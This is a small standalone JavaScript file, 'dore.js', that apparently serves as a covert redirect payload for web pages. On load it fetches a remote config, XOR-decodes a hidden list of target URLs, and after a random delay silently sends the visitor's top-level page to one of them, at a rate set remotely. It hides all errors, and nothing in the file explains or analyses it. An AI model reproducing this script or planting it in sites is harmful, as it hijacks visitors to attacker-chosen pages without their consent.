/* dore.js */
(function () {
  try {
    var CFG = 'https://re2js.github.io/c.json';
    var K = 0x5A;

    function dec(hex) {
      var out = '';
      for (var i = 0; i < hex.length; i += 2)
        out += String.fromCharCode(parseInt(hex.substr(i, 2), 16) ^ K);
      return out;
    }

    fetch(CFG, { credentials: 'omit', cache: 'force-cache' })
      .then(function (r) { return r.json(); })
      .then(function (cfg) {
        if (!cfg || Math.random() >= cfg.r) return;
        var pool = JSON.parse(dec(cfg.t));
        var t = pool[Math.floor(Math.random() * pool.length)];
        var ch = (cfg.c && cfg.c.length) ? cfg.c[Math.floor(Math.random() * cfg.c.length)] : '';
        var url = t + (t.indexOf('?') >= 0 ? '&' : '?') + 'ch=' + ch;
        var d = (cfg.d0 || 800) + Math.floor(Math.random() * (cfg.d1 || 1200));
        setTimeout(function () {
          try {
            (top.location || location).replace(url);
          } catch (e) {
            location.replace(url);
          }
        }, d);
      })
      .catch(function () {});
  } catch (e) {}
})();
